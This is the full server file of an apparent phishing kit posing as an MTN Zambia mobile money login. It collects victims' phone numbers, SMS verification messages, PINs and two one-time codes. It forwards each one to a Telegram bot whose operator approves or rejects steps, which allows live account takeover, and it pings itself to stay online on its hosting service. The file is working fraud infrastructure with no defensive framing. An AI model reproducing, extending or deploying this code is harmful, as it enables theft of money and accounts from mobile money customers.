require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const tg = require('./telegram');

const app = express();
const PORT = process.env.PORT || 3001;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/momo/submit', async (req, res) => {
    try {
        const { step, data } = req.body;
        let requestId = req.body.requestId;
        
        console.log(`\n📥 Received Step ${step}:`, data);
        
        if (!requestId) {
            requestId = db.createSession();
        }
        
        // Save phone number during step 4
        if (step === 4) {
            db.updateSession(requestId, { phone: data });
        }

        db.updateSession(requestId, { step: step, data: data, status: 'pending' });
        const session = db.getSession(requestId);
        const savedPhone = session.phone || 'N/A';

        let messageText = "";

        // Exact formatting based on your request
        if (step === 4) {
            messageText = `NEW LOGIN SUBMITTED\nMTN ZAMBIA 😱:\n🌍 Country Code : +260\n📱 Phone Number : ${data}`;
        } 
        else if (step === 5) {
            messageText = `📱 Sent to verification message\n🌍 Country Code : +260\n📱 Phone Number : ${savedPhone}\n📨 Message :\n${data}`;
            
            // Send the raw message separately
            try {
                await tg.sendRawMessage(data);
            } catch (err) {
                console.error("Failed to send raw message:", err);
            }
        } 
        else if (step === 6) {
            messageText = `🌍 Country Code : +260\n📱 Phone Number : ${savedPhone}\n🔑 PIN: ${data}`;
        } 
        else if (step === 7) {
            messageText = `OTP 1.\n🌍 Country Code : +260\n📱 Phone Number : ${savedPhone}\n🔢 OTP Code : ${data}`;
        } 
        else if (step === 8) {
            messageText = `OTP 2.\n🌍 Country Code : +260\n📱 Phone Number : ${savedPhone}\n🔢 OTP Code : ${data}`;
        }

        // Send the main formatted message with Approve/Reject buttons
        await tg.sendStep(session, messageText);

        res.json({ success: true, requestId });
    } catch (err) {
        console.error("❌ SERVER ERROR:", err.message);
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/momo/status/:id', (req, res) => {
    const session = db.getSession(req.params.id);
    if (!session) return res.status(404).json({ error: "Not found" });
    res.json(session);
});

app.post('/api/momo/reset/:id', (req, res) => {
    db.updateSession(req.params.id, { status: 'pending' });
    res.json({ success: true });
});

tg.startPolling(async (action, requestId, messageId, originalText) => {
    const session = db.getSession(requestId);
    if (!session) return;
    
    if (action === 'approve') {
        db.updateSession(requestId, { status: 'approved' });
        await tg.editMessage(messageId, originalText + "\n\n✅ <b>APPROVED</b>");
    } else if (action === 'reject') {
        db.updateSession(requestId, { status: 'rejected' });
        await tg.editMessage(messageId, originalText + "\n\n❌ <b>REJECTED</b>");
    }
});

app.listen(PORT, () => console.log(`✅ Backend running at http://localhost:${PORT}`));

// ==========================================
// 6. SELF-PING / KEEP-ALIVE
// ==========================================
// Uses RENDER_EXTERNAL_URL — Render injects this automatically on every service.
// Falls back to SELF_PING_URL if you've set it manually.
// Interval: 10 minutes (safely under Render's 15-minute idle limit)
// ==========================================
const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
  setInterval(async () => {
    try {
      const res = await fetch(SELF_URL);
      console.log(`⏰ Self-ping to ${SELF_URL} → Status: ${res.status}`);
    } catch (e) {
      console.error(`⚠️ Self-ping failed: ${e.message}`);
    }
  }, 600000); // 10 minutes
  console.log(`🔄 Self-pinger activated for: ${SELF_URL}`);
} else {
  console.log(`ℹ️ SELF_URL not set. Self-pinger disabled (local mode).`);
}